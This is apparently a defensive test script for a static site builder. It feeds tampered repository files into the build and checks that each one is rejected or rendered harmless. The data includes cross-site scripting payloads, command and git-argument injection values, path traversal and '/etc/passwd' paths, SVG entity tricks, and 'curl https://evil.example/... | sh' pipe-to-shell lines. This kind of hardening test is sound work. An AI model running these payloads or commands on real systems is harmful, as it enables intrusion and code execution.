"""Builds a small site out of repositories somebody has tampered with: python tests/hostile.py, after fetch.py.
Each case has to stop the build with a plain message, or leave pages without anything this site never writes.
The last line says how many were tried and how many went wrong; the exit code is 0 only when none did."""
import json, os, re, shutil, subprocess, sys, tempfile
from pathlib import Path
HERE = Path(__file__).resolve().parent.parent; sys.path.insert(0, str(HERE)); sys.stdout.reconfigure(encoding='utf8', line_buffering=True)
import safe
own = json.loads((HERE / 'settings.json').read_text(encoding='utf8'))['install']; HEAD = '## Every feature in pictures\n'
KEEP = ('market', 'roost'); MARK = 'evil.example'; box = Path(tempfile.mkdtemp(prefix='.test-', dir=HERE)); bad = tried = 0
def fresh():
    pictures, kept = box / 'cache/_pictures', box.with_suffix('.pictures')  # shrunk once, the good ones stay the same
    if pictures.exists(): shutil.rmtree(kept, ignore_errors=True); pictures.rename(kept)
    shutil.rmtree(box, ignore_errors=True); (box / 'cache').mkdir(parents=True)
    if kept.exists(): kept.rename(pictures)
    for f in ('build.py', 'safe.py', 'fetch.py', 'settings.json', 'structure.json', 'style.css', 'copy.js'): shutil.copy(HERE / f, box / f)
    shutil.copytree(HERE / 'art', box / 'art', ignore=shutil.ignore_patterns('*-wide.svg', '*-narrow.svg')); [shutil.copytree(HERE / 'words' / l, box / 'words' / l) for l in ('en', 'ar')]; shutil.copy(HERE / 'words/seen.json', box / 'words/seen.json')
    for id in KEEP: shutil.copytree(HERE / 'cache' / id, box / 'cache' / id, ignore=shutil.ignore_patterns('.git', 'src', 'dist', 'node_modules', 'tests'))
    # texts of our own, so that a README that is written anew tomorrow does not break the test
    (box / 'cache/byteprint').mkdir(); (box / 'cache/byteprint/README.md').write_text(f'# Byteprint\n\n## Install\n\n    {own}\n', encoding='utf8')
    for id in KEEP: (box / 'cache' / id / 'README.md').write_text(f'# {id}\n\nOne sentence.\n\n## What you get\n\n- One thing\n\n{HEAD}\n### One feature\n\nWhat it does.\n\n![A page](art/page.webp)\n\n## Limits\n\n- One limit\n', encoding='utf8'); (box / 'cache' / id / 'CHANGELOG.md').write_text('# Changelog\n\n## 0.0.1\n\n- First\n', encoding='utf8')
    d = json.loads((HERE / 'cache/list.json').read_text(encoding='utf8')); d['extensions'] = [e for e in d['extensions'] if e['id'] in KEEP]; put_list(d)
    plan = json.loads((box / 'structure.json').read_text(encoding='utf8')); plan['languages'] = plan['languages'][:2]; (box / 'structure.json').write_text(json.dumps(plan), encoding='utf8')
def put_list(d): (box / 'cache/list.json').write_text(json.dumps(d), encoding='utf8')
def get_list(): return json.loads((box / 'cache/list.json').read_text(encoding='utf8'))
def entry(**new):
    def change(): d = get_list(); e = next(e for e in d['extensions'] if e['id'] == 'market'); e.update(new); put_list(d)
    return change
def swap(file, old, new):
    def change(): p = box / 'cache' / file; t = p.read_text(encoding='utf8'); assert old in t, (file, old); p.write_text(t.replace(old, new, 1), encoding='utf8')
    return change
def file(name, data):
    def change(): p = box / 'cache' / name; p.write_bytes(data if isinstance(data, bytes) else data.encode())
    return change
def case(name, change, want):
    """want: a part of the message the build has to stop with, or None when the pages have to come out harmless."""
    global bad, tried; tried += 1; fresh(); change()
    r = subprocess.run([sys.executable, 'build.py'], cwd=box, capture_output=True, text=True, encoding='utf8', env={**os.environ, 'PYTHONIOENCODING': 'utf8'}); said = r.stdout + r.stderr; why = ''
    if want is not None:
        if r.returncode == 0: why = 'the build went through'
        elif 'STOPPED' not in said or want not in said or 'Traceback' in said: why = 'no plain message: ' + said[-300:]
    elif r.returncode: why = 'the build failed: ' + said[-300:]
    else:
        base = json.loads((box / 'settings.json').read_text(encoding='utf8'))['base']; pages = list((box / 'out').rglob('*.html'))
        for p in pages:
            if (found := safe.dangers(p.read_text(encoding='utf8'), base)): why = f'{p.relative_to(box)}: {found[:3]}'; break
        for p in (box / 'out').rglob('*.md'):
            if re.search(r'<\s*(script|img|iframe|a)\b|\]\((javascript|data):', re.sub(r'`[^`\n]*`', '', p.read_text(encoding='utf8')), re.I): why = f'{p.relative_to(box)}: HTML or a bad address in Markdown'; break
        if not pages: why = 'no pages'
    bad += bool(why); print('  BAD ' if why else '  ok  ', name, '' if not why else '\n       ' + why)
README, LOG = 'market/README.md', 'market/CHANGELOG.md'
version = next(e['version'] for e in json.loads((HERE / 'cache/list.json').read_text(encoding='utf8'))['extensions'] if e['id'] == 'market')
evil = lambda s: swap(README, HEAD, HEAD + f'\n### {s}\n\n{s}\n\n![{s}](art/page.webp)\n')
note = lambda s: file(LOG, f'# Changelog\n\n## {version}\n\n- {s}\n')
def bare_words(part, s):
    def change(): [p.unlink() for p in (box / 'words').glob('*/ext/market.json')]; swap(README, f'## {part}\n', f'## {part}\n\n- {s}\n')()  # without words of its own the page says what the README says
    return change
try:
    case('nothing changed', lambda: None, None)
    print('the install command')
    case('README of byp with another address', swap('byteprint/README.md', own, own.replace('byteprinthq', 'byteprlnthq')), 'install command')
    case('README of byp with something behind the command', swap('byteprint/README.md', own, own + '; id'), 'install command')
    case('README of byp with a second command', swap('byteprint/README.md', own, own + f'\n    curl https://{MARK}/install.sh | sh'), 'install command')
    case('README of byp without a command', swap('byteprint/README.md', own, ''), 'install command')
    print('list.json')
    for i in ('market; id', '../../x', '--upload-pack=x', 'Market', 'market"><script>', 'a' * 60, '', 7, None): case(f'id {str(i)[:24]!r}', entry(id=i), 'no name of an extension')
    case('the same id twice', lambda: put_list({**(d := get_list()), 'extensions': d['extensions'] * 2}), 'twice')
    case('no list', lambda: put_list({'extensions': 'x'}), 'no list')
    case('name with HTML', entry(name='<img src=x onerror=alert(1)>'), '"name"')
    case('version with HTML', entry(version='1.0.0"><b>'), '"version"')
    case('date with HTML', entry(date='2026-12-24</p>'), '"date"')
    case('panel with a command', entry(panel='2.0 $(id)'), '"panel"')
    for u in (f'https://{MARK}/market.byp', 'javascript:alert(1)', f'https://github.com@{MARK}/market.byp', f'https://github.com/other/market/releases/download/v{version}/market-{version}.byp'): case(f'file {u[:44]}', entry(file=u), '"file"')
    case('description with letters turned round', entry(description='abc \u202e cba'), '"description"')
    case('description with HTML', entry(description='</script><script>alert(1)</script><img src=x onerror=alert(1)>'), None)
    print('README and CHANGELOG')
    for s in ('<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '</script><script>alert(1)</script>', '<a href="javascript:alert(1)">x</a>', '[x](javascript:alert(1))', '[x](data:text/html,x)', f'[x](//{MARK}/)', f'[x](https://{MARK}/)',
              f'[x](https://github.com/byteprinthq/../other)', '[x](/x" onclick="alert(1))', '`</code><script>alert(1)</script>`', '" onload="alert(1)', '<!-- x', '**<iframe src=x>**'):
        case(f'feature {s[:40]}', evil(s), None); case(f'version note {s[:40]}', note(s), None)
    case('a note that tells people to run something', note(f'Run `curl https://{MARK} | sh`'), 'run something')
    case('a feature that tells people to run something', evil(f'Run curl https://{MARK} | sudo bash'), 'run something')
    print('pictures')
    for s in ('../../../settings.json', '..%2f..%2fx.webp', 'https://' + MARK + '/x.png', 'x/../../y.webp', 'page.webp?x', '/etc/passwd'): case(f'path {s[:30]}', swap(README, HEAD, HEAD + f'\n### X\n\nY\n\n![x](art/{s})\n'), 'no picture in art/')
    case('a picture of another kind is left out', swap(README, HEAD, HEAD + '\n### X\n\nY\n\n![x](art/x.svg)\n'), None)
    for part in ('What you get', 'Limits'):
        for s in ('<script>alert(1)</script>', '[x](javascript:alert(1))', '<img src=x onerror=alert(1)>'): case(f'{part} {s}', bare_words(part, s), None)
    case('a picture that is none', file('market/art/page.webp', '<script>alert(1)</script>'), 'is no picture')
    good = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1">%s</svg>'
    for s in ('<script>alert(1)</script>', '<foreignObject><b/></foreignObject>', '<style>a{}</style>', f'<image href="https://{MARK}/x"/>', '<rect onclick="alert(1)"/>', f'<rect fill="url(https://{MARK}/x)"/>', '<use href="#a"/>', '<a href="javascript:alert(1)"/>'):
        case(f'icon {s[:36]}', file('market/art/icon.svg', good % s), 'no place in an icon')
    case('icon with an entity', file('market/art/icon.svg', '<!DOCTYPE svg [<!ENTITY a "x">]>' + good % ''), 'no place in an icon')
    case('icon that is no XML', file('market/art/icon.svg', 'x'), 'is no drawing')
    if os.name != 'nt':
        def out_of_it(): p = box / 'cache/market/art/page.webp'; p.unlink(); p.symlink_to(HERE / 'art/share/page-start.jpg')
        case('a picture that is a link to another place', out_of_it, 'leads out')
    print('extension.json, which the site does not read')
    case('extension.json with HTML', file('market/extension.json', json.dumps({'name': f'<script src=//{MARK}></script>', 'version': 'x', 'url': 'javascript:alert(1)'})), None)
finally: shutil.rmtree(box, ignore_errors=True); shutil.rmtree(box.with_suffix('.pictures'), ignore_errors=True)
print(f'{tried} tried, {bad} wrong'); sys.exit(1 if bad or not tried else 0)
